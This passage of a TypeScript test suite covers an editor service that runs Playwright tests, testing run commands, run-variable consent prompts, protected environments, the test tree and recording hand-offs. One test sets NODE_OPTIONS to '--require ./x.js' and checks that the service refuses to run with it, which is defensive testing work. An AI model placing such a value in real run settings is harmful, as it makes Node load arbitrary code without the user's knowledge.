    })) as TestsForFile;
    expect(reached.basis).toBe('reach');
    expect(reached.tests.map((t) => t.title)).toEqual(['pays', 'pays by card']);
    const defined = (await client.sendRequest('piwi/testsForFile', {
      uri: uri('tests/checkout.spec.ts'),
    })) as TestsForFile;
    expect(defined).toMatchObject({ basis: 'defined', tests: [{ id: 1, title: 'pays', status: 'passed' }] });
    const command = (await client.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
    })) as RunCommand;
    expect(command).toEqual({
      cwd: dir,
      args: ['tests/checkout.spec.ts:3'],
      command: 'npx playwright test tests/checkout.spec.ts:3',
      env: {
        PIWI_ORIGIN: 'editor',
        PIWI_ORIGIN_REF: command.ref,
        PIWI_RUN_CHANNEL: RECORD_CHANNEL,
        PIWI_RECORD_CHANNEL: RECORD_CHANNEL,
      },
      ref: expect.stringMatching(/^ed-[0-9a-f]{8}$/),
      name: 'checkout.spec.ts:3',
    });
  });

  test('asks before a run gets the project’s run variables, and runs nothing when they cannot be set', async () => {
    const runArgs = () =>
      client.sendRequest('piwi/runArgs', {
        uri: uri('tests/checkout.spec.ts'),
        testIds: [1],
      }) as Promise<RunCommand | null>;
    const asked: string[] = [];
    let answer: { title: string } | null = { title: 'Not now' };
    const prompt = client.onRequest('window/showMessageRequest', (params: { message: string }) => {
      asked.push(params.message);
      return answer;
    });
    projectRunVariables = { runVariables: [{ name: 'TENANT', value: 'acme' }] };
    try {
      await client.sendRequest('piwi/refresh');
      // Not now: nothing runs, and the next run asks again.
      expect(await runArgs()).toBeNull();
      expect(asked).toEqual([
        'Acme Mugs sets run variables that every run Piwi starts for its tests gets: TENANT=acme. Run its tests with them?',
      ]);
      answer = { title: 'Allow' };
      const command = await runArgs();
      expect(asked).toHaveLength(2);
      // The command stays the same: the variables go to the run's environment, before the service's own.
      expect(command).toMatchObject({
        command: 'npx playwright test tests/checkout.spec.ts:3',
        env: { TENANT: 'acme', PIWI_ORIGIN: 'editor', PIWI_ORIGIN_REF: command!.ref },
      });
      expect(Object.keys(command!.env!)[0]).toBe('TENANT');
      // Their names, never their values, so the run's runner snapshot can say which ones the run variables set.
      expect(command!.env!.PIWI_RUN_VARIABLE_NAMES).toBe('TENANT');
      // Allowed once, the same values run without asking again.
      expect(await runArgs()).not.toBeNull();
      expect(asked).toHaveLength(2);

      projectRunVariables = { runVariables: [{ name: 'NODE_OPTIONS', value: '--require ./x.js' }] };
      await client.sendRequest('piwi/refresh');
      expect(await runArgs()).toBeNull();
      expect(asked).toHaveLength(2);
    } finally {
      prompt.dispose();
      projectRunVariables = null;
      await client.sendRequest('piwi/refresh');
    }
  });

  test('runs for the environment chosen for the folder, and asks before every run against a protected one', async () => {
    const runArgs = (extra: Record<string, unknown> = {}) =>
      client.sendRequest('piwi/runArgs', {
        uri: uri('tests/checkout.spec.ts'),
        testIds: [1],
        ...extra,
      }) as Promise<RunCommand | null>;
    const choose = (environmentId: number | null) =>
      client.sendRequest('piwi/setEnvironment', { root: dir, environmentId }) as Promise<SetEnvironmentResult | null>;
    const asked: string[] = [];
    let answer: (message: string) => { title: string } | null = () => ({ title: 'Allow' });
    const prompt = client.onRequest('window/showMessageRequest', (params: { message: string }) => {
      asked.push(params.message);
      return answer(params.message);
    });
    const staging = environmentRecord(4, 'staging', 'Staging', { description: 'Reset every night.' });
    const qa = environmentRecord(6, 'qa', 'QA');
    const production = environmentRecord(5, 'production', 'Production', { protected: true, requiredTags: ['@smoke'] });
    projectEnvironments = {
      environments: [staging, qa, production, environmentRecord(7, 'old', 'Old', { archived: true })],
    };
    // The project sets TENANT; Staging and QA set nothing of their own.
    const tenant = [{ name: 'TENANT', value: 'acme' }];
    environmentRunVariables.set(4, { runVariables: tenant, environment: environmentForRun(staging) });
    environmentRunVariables.set(6, { runVariables: tenant, environment: environmentForRun(qa) });
    environmentRunVariables.set(5, { runVariables: [], environment: environmentForRun(production) });
    const status = async () => ((await client.sendRequest('piwi/status')) as StatusResult).contexts[0]!;
    try {
      await client.sendRequest('piwi/refresh');
      // None first, then the project's environments the instance did not archive.
      const choices = (await client.sendRequest('piwi/environments', { root: dir })) as EnvironmentsResult;
      expect(choices.title).toBe('Run the tests of Acme Mugs for…');
      expect(choices.items.map((item) => [item.id, item.label, item.description, item.picked])).toEqual([
        [null, 'None', 'the Playwright config decides', true],
        [4, 'Staging', 'staging', false],
        [6, 'QA', 'qa', false],
        [5, 'Production', 'production', false],
      ]);
      expect(choices.items[1]!.detail).toBe('Reset every night.');
      expect(choices.items[3]!.detail).toBe(
        'Protected: each run is confirmed, and only the tests tagged @smoke run, beside the setup and teardown projects they depend on, which Playwright runs whole.',
      );
      expect((await status()).environment).toMatchObject({ id: null, text: 'No environment' });
      expect(await client.sendRequest('piwi/environments', { root: '/elsewhere' })).toBeNull();

      // The choice names the instance and the project, which the client keeps; an id the project lists not is refused.
      expect(await choose(4)).toEqual({ kept: { id: 4, name: 'Staging', serverUrl: url, projectId: 7 } });
      expect(await choose(9)).toEqual({ kept: { id: 4, name: 'Staging', serverUrl: url, projectId: 7 } });
      expect((await status()).environment?.text).toBe('Staging');
      const command = await runArgs();
      expect(asked).toEqual([
        'Acme Mugs and its environment Staging set run variables that every run Piwi starts for its tests against Staging gets: TENANT=acme PIWI_ENVIRONMENT=staging. Run its tests with them?',
      ]);
      expect(command).toMatchObject({
        command: 'npx playwright test tests/checkout.spec.ts:3',
        env: { TENANT: 'acme', PIWI_ENVIRONMENT: 'staging', PIWI_ORIGIN: 'editor' },
      });
      expect(command!.protected).toBeUndefined();
      // The same variables for another environment are another set: asked again.
      await choose(6);
      expect(await runArgs()).toMatchObject({ env: { TENANT: 'acme', PIWI_ENVIRONMENT: 'qa' } });
      expect(asked).toHaveLength(2);

      // A protected environment asks before every run, and keeps it to the required tags, the run's own filter kept.
      await choose(5);
      expect((await status()).environment?.protected).toBe(true);
      answer = () => ({ title: 'Not now' });
      expect(await runArgs()).toBeNull();
      expect(asked[2]).toBe(
        'Production is a protected environment of Acme Mugs: only the tests tagged @smoke run, beside the setup and teardown projects they depend on, which Playwright runs whole. Run against Production?',
      );
      answer = () => ({ title: 'Run against Production' });
      const kept = await runArgs({ grepInvert: 'slow' });
      const filter = requiredTagsGrepInvert(['@smoke'], 'slow');
      expect(kept).toMatchObject({
        args: ['tests/checkout.spec.ts:3', '--grep-invert', filter],
        command: `npx playwright test tests/checkout.spec.ts:3 --grep-invert "${filter}"`,
        env: { PIWI_ENVIRONMENT: 'production' },
        protected: true,
      });
      expect(await runArgs()).not.toBeNull();
      expect(asked).toHaveLength(5);
      // An own pattern that matches letters in their case cannot be kept in the filter: nothing runs, a notice says why.
      const said: Notice[] = [];
      const listening = client.onNotification('piwi/notice', (n: Notice) => {
        said.push(n);
      });
      try {
        expect(await runArgs({ grepInvert: '/Slow/' })).toBeNull();
        expect((await waitFor(() => said[0])).message).toBe(
          "Piwi runs nothing against Production: --grep-invert /Slow/ matches letters in their case, which a protected environment's run cannot keep: it reads --grep-invert ignoring case, as --grep-invert /Slow/i does.",
        );
      } finally {
        listening.dispose();
      }
      expect(await runArgs({ grepInvert: '/slow/i' })).toMatchObject({ args: kept!.args });
      expect(asked).toHaveLength(7);

      // An environment the project no longer has runs nothing, and the item says so.
      await choose(4);
      projectEnvironments = { environments: [qa, production] };
      environmentRunVariables.delete(4);
      await client.sendRequest('piwi/refresh');
      expect((await status()).environment).toMatchObject({ id: 4, text: 'Staging' });
      expect((await status()).environment?.tooltip).toMatch(/^Staging is no longer one of Acme Mugs’s environments/);
      expect(await runArgs()).toBeNull();
      expect(asked).toHaveLength(7);
      // None stays offered, and is chosen.
      expect(await choose(null)).toEqual({ kept: null });
    } finally {
      prompt.dispose();
      await choose(null);
      projectEnvironments = null;
      environmentRunVariables.clear();
      await client.sendRequest('piwi/refresh');
    }
  });

  test('finds the test at the cursor, and the tests of its spec', async () => {
    const at = (file: string, line: number) =>
      client.sendRequest('piwi/testAt', { uri: file, line, character: 2 }) as Promise<TestAtResult>;
    const rows = uri('tests/rows.spec.ts');
    const spec = { uri: rows, testIds: [3], location: 'tests/rows.spec.ts' };
    // Anywhere from its `test(` line to the line its call ends on.
    for (const line of [3, 6, 7]) {
      expect(await at(rows, line)).toEqual({
        test: {
          id: 3,
          title: 'removes a row',
          file: 'tests/rows.spec.ts',
          status: 'failed',
          url: `${url}/test-cases/3`,
        },
        spec,
        location: 'tests/rows.spec.ts:4',
      });
    }
    expect(await at(rows, 1)).toEqual({ test: null, spec, location: null });
    expect(await at(rows, 8)).toEqual({ test: null, spec, location: null });
    expect(await at(uri('tests/checkout.spec.ts'), 2)).toMatchObject({
      test: { id: 1, title: 'pays' },
      location: 'tests/checkout.spec.ts:3',
    });
    expect(await at(uri('tests/pages/checkout.page.ts'), 3)).toEqual({ test: null, spec: null, location: null });
    const elsewhere = pathToFileURL(path.join(os.tmpdir(), 'piwi-elsewhere', 'a.spec.ts')).href;
    expect(await at(elsewhere, 0)).toEqual({ test: null, spec: null, location: null });
  });

  test('finds the test at the cursor by its describe blocks, among tests of one title', async () => {
    const at = (line: number) =>
      client.sendRequest('piwi/testAt', {
        uri: uri('tests/described.spec.ts'),
        line,
        character: 2,
      }) as Promise<TestAtResult>;
    write('tests/described.spec.ts', DESCRIBED);
    try {
      expect(await at(2)).toMatchObject({
        test: { id: 11, title: 'pays', status: 'passed' },
        spec: { testIds: [11, 12] },
        location: 'tests/described.spec.ts:3',
      });
      expect(await at(6)).toMatchObject({
        test: { id: 12, title: 'pays', status: 'failed' },
        location: 'tests/described.spec.ts:6',
      });
    } finally {
      fs.rmSync(path.join(dir, 'tests/described.spec.ts'));
    }
  });

  test('finds the only case of a title at the cursor when its describe blocks do not read, none among several', async () => {
    const at = (line: number) =>
      client.sendRequest('piwi/testAt', {
        uri: uri('tests/unread.spec.ts'),
        line,
        character: 2,
      }) as Promise<TestAtResult>;
    write('tests/unread.spec.ts', UNREAD);
    try {
      expect(await at(3)).toMatchObject({ test: { id: 21, title: 'pays' }, location: 'tests/unread.spec.ts:4' });
      expect(await at(4)).toMatchObject({
        test: null,
        spec: { testIds: [21, 22, 23] },
        location: 'tests/unread.spec.ts:5',
      });
    } finally {
      fs.rmSync(path.join(dir, 'tests/unread.spec.ts'));
    }
  });

  test('finds no test in a spec another runner gives its test, beside the suite', async () => {
    write(
      'tests/unit.test.ts',
      "import { test, expect } from 'vitest';\n\ntest('adds', () => {\n  expect(1 + 1).toBe(2);\n});\n",
    );
    try {
      expect(
        await client.sendRequest('piwi/testAt', { uri: uri('tests/unit.test.ts'), line: 2, character: 2 }),
      ).toEqual({ test: null, spec: null, location: null });
    } finally {
      fs.rmSync(path.join(dir, 'tests/unit.test.ts'));
    }
  });
});

/** Each spec of a tree, with its tests, as its folders nest them. */
function specsOf(nodes: readonly TestTreeNode[]): Array<{ uri: string | null; label: string; tests: TreeTest[] }> {
  return nodes.flatMap((n) =>
    n.kind === 'spec'
      ? [{ uri: n.uri, label: n.label, tests: testsOf(n.children) }]
      : n.kind === 'folder'
        ? specsOf(n.children)
        : [],
  );
}

/** The tests of a tree, first to last. */
function testsOf(nodes: readonly TestTreeNode[]): TreeTest[] {
  return nodes.flatMap((n) => (n.test ? [n.test] : testsOf(n.children)));
}

/** The first node of a tree that `pick` takes. */
function nodeOf(nodes: readonly TestTreeNode[], pick: (n: TestTreeNode) => boolean): TestTreeNode | undefined {
  for (const n of nodes) {
    if (pick(n)) return n;
    const found = nodeOf(n.children, pick);
    if (found) return found;
  }
  return undefined;
}

describe('the test tree', () => {
  test('before a config is listed, lists the catalog’s specs as they stand, each test with its latest result', async () => {
    const items = (await client.sendRequest('piwi/testItems', {})) as TestItemsResult;
    expect(items.contexts).toHaveLength(1);
    expect(items.contexts[0]).toMatchObject({ root: dir, label: path.basename(dir), listing: { at: null } });
    expect(specsOf(items.contexts[0]!.nodes)).toEqual([
      {
        uri: uri('tests/checkout.spec.ts'),
        label: 'checkout.spec.ts',
        tests: [
          {
            title: 'pays',
            suite: [],
            line: 2,
            // As its open document stands: an earlier test opened it with a body.
            endLine: expect.any(Number),
            location: 'tests/checkout.spec.ts:3',
            testCaseId: 1,
            status: 'passed',
            failure: null,
            url: `${url}/test-cases/1`,
            // The catalog's tags, owner and latest duration, and the project's quarantine.
            tags: ['@smoke', '@checkout'],
            owner: 'ada',
            quarantined: true,
            resultDurationMs: 988,
            root: dir,
            uri: uri('tests/checkout.spec.ts'),
            playwright: [],
          },
        ],
      },
      {
        uri: uri('tests/rows.spec.ts'),
        label: 'rows.spec.ts',
        tests: [
          expect.objectContaining({
            title: 'removes a row',
            line: 3,
            endLine: 7,
            location: 'tests/rows.spec.ts:4',
            testCaseId: 3,
            status: 'failed',
            failure: expect.objectContaining({ line: 6, executionId: 900, state: 'failing' }),
            // The failure's own duration, not the catalog's run's.
            resultDurationMs: 5012,
          }),
        ],
      },
    ]);
    // The fixture has no Playwright: the listing says why, and the tree has no Not in this checkout group.
    const listed = await waitFor(async () => {
      const again = (await client.sendRequest('piwi/testItems', {})) as TestItemsResult;
      return again.contexts[0]?.listing?.error ? again : undefined;
    });
    expect(listed.contexts[0]!.listing).toEqual({
      at: null,
      error: 'Playwright is not installed in the fixture.',
      running: false,
    });
    expect(listed.contexts[0]!.nodes.map((n) => n.kind)).not.toContain('notInCheckout');
  });

  test('answers the specs it is asked for, a test Piwi does not know and its describe blocks included', async () => {
    write(
      'tests/grouped.spec.ts',
      [
        "import { test } from '@playwright/test';",
        "test.describe('cart', () => {",
        "  test.describe.serial('as a guest', () => {",
        "    test('pays', async () => {});",
        '  });',
        "  test('is new', async () => {});",
        '});',
        '',
      ].join('\n'),
    );
    const items = (await client.sendRequest('piwi/testItems', {
      uris: [uri('tests/grouped.spec.ts'), uri('tests/pages/checkout.page.ts')],
      catalog: false,
    })) as TestItemsResult;
    expect(items.contexts).toHaveLength(1);
    // The spec, with the folders above it.
    expect(items.contexts[0]!.nodes.map((n) => [n.kind, n.label])).toEqual([['folder', 'tests']]);
    expect(specsOf(items.contexts[0]!.nodes)).toEqual([
      {
        uri: uri('tests/grouped.spec.ts'),
        label: 'grouped.spec.ts',
        tests: [
          expect.objectContaining({ title: 'pays', suite: ['cart', 'as a guest'], line: 3, testCaseId: 1 }),
          {
            title: 'is new',
            suite: ['cart'],
            line: 5,
            endLine: 5,
            location: 'tests/grouped.spec.ts:6',
            testCaseId: null,
            status: null,
            failure: null,
            url: null,
            tags: [],
            owner: null,
            quarantined: false,
            resultDurationMs: null,
            root: dir,
            uri: uri('tests/grouped.spec.ts'),
            playwright: [],
          },
        ],
      },
    ]);
    // With the catalog's specs, each once.
    const all = (await client.sendRequest('piwi/testItems', {
      uris: [uri('tests/grouped.spec.ts'), uri('tests/rows.spec.ts')],
    })) as TestItemsResult;
    expect(specsOf(all.contexts[0]!.nodes).map((s) => s.label)).toEqual([
      'checkout.spec.ts',
      'grouped.spec.ts',
      'rows.spec.ts',
    ]);
    fs.rmSync(path.join(dir, 'tests/grouped.spec.ts'));
  });

  test('reads no test from a test.skip, test.fixme or test.fail given a description alone', async () => {
    write(
      'tests/marked.spec.ts',
      [
        "import { test } from '@playwright/test';",
        "test('declines a card', async ({ browserName }) => {",
        "  test.skip(browserName === 'webkit', 'no card reader');",
        "  test.fixme('needs a card reader');",
        '  test.fail(`declines ${browserName}`);',
        '});',
        "test.skip('refunds', async () => {});",
        '',
      ].join('\n'),
    );
    try {
      const items = (await client.sendRequest('piwi/testItems', {
        uris: [uri('tests/marked.spec.ts')],
        catalog: false,
      })) as TestItemsResult;
      expect(specsOf(items.contexts[0]!.nodes)).toEqual([
        {
          uri: uri('tests/marked.spec.ts'),
          label: 'marked.spec.ts',
          tests: [
            expect.objectContaining({ title: 'declines a card', line: 1, endLine: 5 }),
            expect.objectContaining({ title: 'refunds', line: 6, endLine: 6 }),
          ],
        },
      ]);
    } finally {
      fs.rmSync(path.join(dir, 'tests/marked.spec.ts'));
    }
  });

  test('takes the tests Playwright lists, each project’s, and puts the catalog’s tests none of them is apart', async () => {
    const LISTED = [
      "import { test } from '@playwright/test';",
      'for (const n of [1, 2]) test(`adds mug ${n}`, async () => {});',
      "test.describe('cart', () => {",
      "  test('pays', async () => {});",
      '});',
      '',
    ].join('\n');
    // Written with the line endings of a Windows checkout.
    write('tests/listed.spec.ts', LISTED.replace(/\n/g, '\r\n'));
    // The listing starts after the spec was last written.
    await new Promise((resolve) => setTimeout(resolve, 20));
    const test = (fields: Record<string, unknown>) => ({
      id: 'id',
      file: 'tests/listed.spec.ts',
      line: 2,
      column: 26,
      title: 'adds mug 1',
      suites: [],
      project: 'chromium',
      tags: [],
      ...fields,
    });
    const tests = [
      test({ id: 'm1' }),
      test({ id: 'm2', title: 'adds mug 2' }),
      test({ id: 'pc', line: 4, column: 3, title: 'pays', suites: [{ title: 'cart', line: 3 }], tags: ['@smoke'] }),
      // Firefox runs only when `--project` names it.
      test({
        id: 'pf',
        line: 4,
        column: 3,
        title: 'pays',
        suites: [{ title: 'cart', line: 3 }],
        project: 'firefox',
        onlyNamed: true,
      }),
      test({ id: 'cc', file: 'tests/checkout.spec.ts', line: 3, column: 1, title: 'pays' }),
      test({ id: 'cf', file: 'tests/checkout.spec.ts', line: 3, column: 1, title: 'pays', project: 'firefox' }),
    ];
    listRunner = () => Promise.resolve({ stdout: `PIWI_TESTS ${JSON.stringify(tests)}\n`, stderr: '' });
    try {
      // Read the configs again: the listed config is listed again, and its tree pushed.
      await client.sendRequest('piwi/refresh');
      const pushed = await waitFor(() =>
        testItemsPushes.find((p) => p.contexts[0]?.listing?.at !== null && p.contexts[0]?.listing?.error === null),
      );
      const nodes = pushed.contexts[0]!.nodes;
      const specs = specsOf(nodes);
      // The catalog's rows.spec.ts is not listed: the tree is the listing's.
      expect(specs.map((s) => s.label)).toEqual(['checkout.spec.ts', 'listed.spec.ts']);
      expect(
        specs[1]!.tests.map((t) => [t.title, t.suite, t.line, t.endLine, t.location, t.playwright, t.tags]),
      ).toEqual([
        ['adds mug 1', [], 1, 1, 'tests/listed.spec.ts:2', [{ project: 'chromium', id: 'm1' }], []],
        ['adds mug 2', [], 1, 1, 'tests/listed.spec.ts:2', [{ project: 'chromium', id: 'm2' }], []],
        [
          'pays',
          ['cart'],
          3,
          3,
          'tests/listed.spec.ts:4',
          [
            { project: 'chromium', id: 'pc' },
            { project: 'firefox', id: 'pf' },
          ],
          ['@smoke'],
        ],
      ]);
      // A test of several projects has a node per project; a describe block spans its lines.
      const cart = nodeOf(nodes, (n) => n.kind === 'describe' && n.label === 'cart')!;
      expect(cart.range).toEqual({ start: 2, end: 4 });
      expect(cart.children[0]!.children.map((p) => [p.kind, p.label, p.runnable])).toEqual([
        ['project', 'chromium', true],
        ['project', 'firefox (only with --project)', true],
      ]);
      // checkout.spec.ts, from the listing or, open with changes, from its text: each test with its projects' ids.
      expect(specs[0]!.tests.map((t) => [t.title, t.testCaseId, t.playwright.map((p) => p.id)])).toEqual([
        ['pays', 1, ['cc', 'cf']],
      ]);
      // The catalog's test of a spec the checkout does not hold, last, in a group no run takes.
      const group = nodes[nodes.length - 1]!;
      expect([group.kind, group.label, group.runnable]).toEqual(['notInCheckout', 'Not in this checkout', false]);
      expect(group.children.map((n) => n.label)).toEqual(['tests/gone.spec.ts']);
      expect(testsOf(group.children)).toEqual([
        expect.objectContaining({ title: 'was deleted', testCaseId: 9, status: 'passed', uri: '', location: '' }),
      ]);
      // Each node picked runs by the narrowest filter Playwright takes, a loop's test by its title too.
      const mug = nodeOf(nodes, (n) => n.kind === 'test' && n.label === 'adds mug 1')!;
      const firefox = cart.children[0]!.children[1]!;
      const debugged = (await client.sendRequest('piwi/testRuns', {
        nodes: [mug.id, firefox.id],
        debug: true,
      })) as RunTestsArgs[];
      const debugging = { headed: true, holdFailures: true, debugging: true };
      expect(debugged).toEqual([
        {
          uri: uri('tests/listed.spec.ts'),
          root: dir,
          testIds: [],
          locations: ['tests/listed.spec.ts:2'],
          grep: 'listed.spec.ts( @[^ ]+)* adds mug 1',
          ...debugging,
        },
        {
          uri: uri('tests/listed.spec.ts'),
          root: dir,
          testIds: [],
          locations: ['tests/listed.spec.ts:4'],
          projects: ['firefox'],
          ...debugging,
        },
      ]);
      const command = async (picked: string[]) => {
        const [run] = (await client.sendRequest('piwi/testRuns', { nodes: picked })) as RunTestsArgs[];
        return ((await client.sendRequest('piwi/runArgs', run)) as RunCommand).command;
      };
      expect(await command([mug.id])).toBe(
        `npx playwright test "^${dir}/tests/listed.spec.ts:2" --grep "listed.spec.ts( @[^ ]+)* adds mug 1"`,
      );
      expect(await command([firefox.id])).toBe(
        `npx playwright test "^${dir}/tests/listed.spec.ts:4" --project firefox`,
      );
      // An unnamed project is `--project=`, which Playwright reads as the projects with no name.
      const unnamed = (await client.sendRequest('piwi/runArgs', {
        uri: uri('tests/listed.spec.ts'),
        root: dir,
        testIds: [],
        locations: ['tests/listed.spec.ts:4'],
        projects: [''],
      })) as RunCommand;
      expect(unnamed.command).toBe(`npx playwright test "^${dir}/tests/listed.spec.ts:4" --project=`);
      // A folder, a spec and a test by their whole paths, anchored at their start.
      expect(await command([nodeOf(nodes, (n) => n.kind === 'folder')!.id])).toBe(
        `npx playwright test "^${dir}/tests/."`,
      );
      expect(await command([`${CONFIG_NODE}${dir}`])).toBe('npx playwright test');
      // The Not in this checkout group runs nothing.
      expect(await client.sendRequest('piwi/testRuns', { nodes: [group.id] })).toEqual([]);
      // Open as the editor holds it, with `\n`: its tests are still the listing's.
      open('tests/listed.spec.ts', LISTED);
      const held = (await client.sendRequest('piwi/testItems', {
        uris: [uri('tests/listed.spec.ts')],
        catalog: false,
      })) as TestItemsResult;
      expect(specsOf(held.contexts[0]!.nodes)[0]!.tests.map((t) => [t.title, t.playwright.length])).toEqual([
        ['adds mug 1', 1],
        ['adds mug 2', 1],
        ['pays', 2],
      ]);
      // An edit the listing has not seen: the spec's tests are read from its text again, a loop's as one test.
      change('tests/listed.spec.ts', LISTED.replace('pays', 'pays twice'), 2);
      const edited = (await client.sendRequest('piwi/testItems', {
        uris: [uri('tests/listed.spec.ts')],
        catalog: false,
      })) as TestItemsResult;
      expect(specsOf(edited.contexts[0]!.nodes)[0]!.tests.map((t) => [t.title, t.playwright.length])).toEqual([
        ['adds mug ${n}', 0],
        ['pays twice', 0],
      ]);
      await client.sendNotification('textDocument/didClose', { textDocument: { uri: uri('tests/listed.spec.ts') } });
    } finally {
      listRunner = NO_PLAYWRIGHT;
      fs.rmSync(path.join(dir, 'tests/listed.spec.ts'));
    }
  });
  test('runs a spec or a line of tests that run only when --project names it in their projects', async () => {
    write('tests/admin.spec.ts', "import { test } from '@playwright/test';\ntest('audits', async () => {});\n");
    await new Promise((resolve) => setTimeout(resolve, 20));
    const listed = (fields: Record<string, unknown>) => ({
      id: 'id',
      file: 'tests/admin.spec.ts',
      line: 2,
      column: 1,
      title: 'audits',
      suites: [],
      project: 'admin',
      tags: [],
      onlyNamed: true,
      ...fields,
    });
    const tests = [
      listed({ id: 'a1' }),
      listed({ id: 'a2', project: 'admin-mobile' }),
      listed({
        id: 'c1',
        file: 'tests/checkout.spec.ts',
        line: 3,
        title: 'pays',
        project: 'chromium',
        onlyNamed: false,
      }),
    ];
    listRunner = () => Promise.resolve({ stdout: `PIWI_TESTS ${JSON.stringify(tests)}\n`, stderr: '' });
    try {
      await client.sendRequest('piwi/refresh');
      await waitFor(() =>
        testItemsPushes.find((p) => specsOf(p.contexts[0]?.nodes ?? []).some((spec) => spec.label === 'admin.spec.ts')),
      );
      const command = async (location: string) =>
        (
          (await client.sendRequest('piwi/runArgs', {
            uri: uri(location.replace(/:\d+$/, '')),
            root: dir,
            testIds: [],
            locations: [location],
          })) as RunCommand
        ).command;
      // Run this spec and the test at the cursor, as the tree runs them.
      expect(await command('tests/admin.spec.ts')).toBe(
        `npx playwright test "^${dir}/tests/admin.spec.ts" --project admin --project admin-mobile`,
      );
      expect(await command('tests/admin.spec.ts:2')).toBe(
        `npx playwright test "^${dir}/tests/admin.spec.ts:2" --project admin --project admin-mobile`,
      );
      // A spec whose tests run without --project names none.
      expect(await command('tests/checkout.spec.ts')).toBe(`npx playwright test "^${dir}/tests/checkout.spec.ts"`);
      // A test the instance knows, run by its id, as the failure's Run with Piwi runs it.
      previewTests = [{ filePath: 'tests/admin.spec.ts', line: 2 }];
      const byId = (await client.sendRequest('piwi/runArgs', {
        uri: uri('tests/admin.spec.ts'),
        root: dir,
        testIds: [5],
      })) as RunCommand;
      expect(byId.command).toBe(
        `npx playwright test "^${dir}/tests/admin.spec.ts:2" --project admin --project admin-mobile`,
      );
      // A spec created after the listing is listed first.
      write(
        'tests/audit.spec.ts',
        "import { test } from '@playwright/test';\ntest('reads the log', async () => {});\n",
      );
      tests.push(listed({ id: 'n1', file: 'tests/audit.spec.ts', title: 'reads the log' }));
      expect(await command('tests/audit.spec.ts')).toBe(
        `npx playwright test "^${dir}/tests/audit.spec.ts" --project admin`,
      );
    } finally {
      previewTests = null;
      listRunner = NO_PLAYWRIGHT;
      fs.rmSync(path.join(dir, 'tests/admin.spec.ts'));
      fs.rmSync(path.join(dir, 'tests/audit.spec.ts'), { force: true });
    }
  });
});

describe('recording from a paused test', () => {
  test('a spec that holds page.pause() runs headed, and its run names the record channel', async () => {
    const paused = SPEC.replace('async ({ page }) => {});', 'async ({ page }) => {\n  await page.pause();\n});');
    write('tests/paused.spec.ts', paused);
    try {
      const command = (await client.sendRequest('piwi/runArgs', {
        uri: uri('tests/paused.spec.ts'),
        testIds: [],
        locations: ['tests/paused.spec.ts:3'],
      })) as RunCommand;
      expect(command.command).toBe(`npx playwright test "^${dir}/tests/paused.spec.ts:3" --headed`);
      expect(command.pauses).toBe(true);
      expect(parseRecordChannel(command.env?.PIWI_RECORD_CHANNEL)).not.toBeNull();
      // A page.pause() left in a comment pauses nothing.
      write('tests/paused.spec.ts', paused.replace('  await page.pause();', '  // await page.pause();'));
      const commented = (await client.sendRequest('piwi/runArgs', {
        uri: uri('tests/paused.spec.ts'),
        testIds: [],
        locations: ['tests/paused.spec.ts:3'],
      })) as RunCommand;
      expect(commented.command).toBe(`npx playwright test "^${dir}/tests/paused.spec.ts:3"`);
      expect(commented.pauses).toBeUndefined();
    } finally {
      fs.rmSync(path.join(dir, 'tests/paused.spec.ts'));
    }
  });

  test('a hand-off the editor declines is refused at once, with why', async () => {
    const command = (await client.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
    })) as RunCommand;
    const channel = parseRecordChannel(command.env?.PIWI_RECORD_CHANNEL)!;
    const requested = new Promise<RecordRequested>((resolve) => {
      const listener = client.onNotification('piwi/recordRequested', (params: RecordRequested) => {
        listener.dispose();
        resolve(params);
      });
    });
    const socket = net.connect(channel.path);
    socket.setEncoding('utf8');
    let heard = '';
    socket.on('data', (chunk: string) => (heard += chunk));
    const closed = new Promise<void>((resolve) => socket.on('close', () => resolve()));
    socket.write(
      `${JSON.stringify({
        type: 'attach',
        token: channel.token,
        file: path.join(dir, 'tests/checkout.spec.ts'),
        line: 3,
        reason: 'breakpoint',
        testIdAttribute: null,
        baseURL: null,
      })}\n`,
    );
    const { handoff } = await requested;
    await client.sendNotification('piwi/declineRecord', {
      handoff,
      message: 'checkout.spec.ts is being recorded into already.',
    });
    await closed;
    expect(JSON.parse(heard)).toEqual({ type: 'refused', message: 'checkout.spec.ts is being recorded into already.' });
  });

  test('a test asking to record is put to the editor, which starts it naming the hand-off', async () => {
    const command = (await client.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [1],
    })) as RunCommand;
    const channel = parseRecordChannel(command.env?.PIWI_RECORD_CHANNEL)!;
    const requested = new Promise<RecordRequested>((resolve) => {
      const listener = client.onNotification('piwi/recordRequested', (params: RecordRequested) => {
        listener.dispose();
        resolve(params);
      });
    });
    const socket = net.connect(channel.path);
    socket.setEncoding('utf8');
    let heard = '';
    socket.on('data', (chunk: string) => (heard += chunk));
    const closed = new Promise<void>((resolve) => socket.on('close', () => resolve()));
    socket.write(
      `${JSON.stringify({
        type: 'attach',
        token: channel.token,
        file: path.join(dir, 'tests/rows.spec.ts'),
        line: 6,
        reason: 'pause',
        testIdAttribute: null,
        baseURL: null,
      })}\n`,
    );
    expect(await requested).toEqual({
      handoff: expect.stringMatching(/^[0-9a-f]{24}$/),
      uri: uri('tests/rows.spec.ts'),
      line: 5,
      reason: 'pause',
    });
    const { handoff } = await requested;
    // This service ships no recorder bundle: the editor's start is refused, and the test hears why.
    const result = (await client.sendRequest('piwi/record', {
      uri: uri('tests/rows.spec.ts'),
      line: 0,
      character: 0,
      into: 'steps',
      handoff,
    })) as RecordResult;
    expect(result).toMatchObject({ ok: false, message: expect.stringMatching(/^The recorder is missing/) });
    await closed;
    expect(JSON.parse(heard)).toMatchObject({ type: 'refused', message: result.message });
    // Asked again, the hand-off is gone.
    expect(
      await client.sendRequest('piwi/record', {
        uri: uri('tests/checkout.spec.ts'),
        line: 0,
        character: 0,
        into: 'steps',
        handoff,
      }),
    ).toEqual({ ok: false, message: 'The test no longer waits for this recording: it went on.' });
  });
});

describe('breakpoints', () => {
  const breakpoints = () => [
    { uri: uri('tests/checkout.spec.ts'), line: 2 },
    { uri: uri('tests/pages/checkout.page.ts'), line: 3 },
    { uri: pathToFileURL(path.join(os.tmpdir(), 'elsewhere.spec.ts')).href, line: 0 },
  ];
  const reporterManifest = 'node_modules/@piwitests/reporter/package.json';

  afterAll(async () => {
    fs.rmSync(path.join(dir, 'node_modules'), { recursive: true, force: true });
    await client.sendRequest('piwi/refresh');
  });

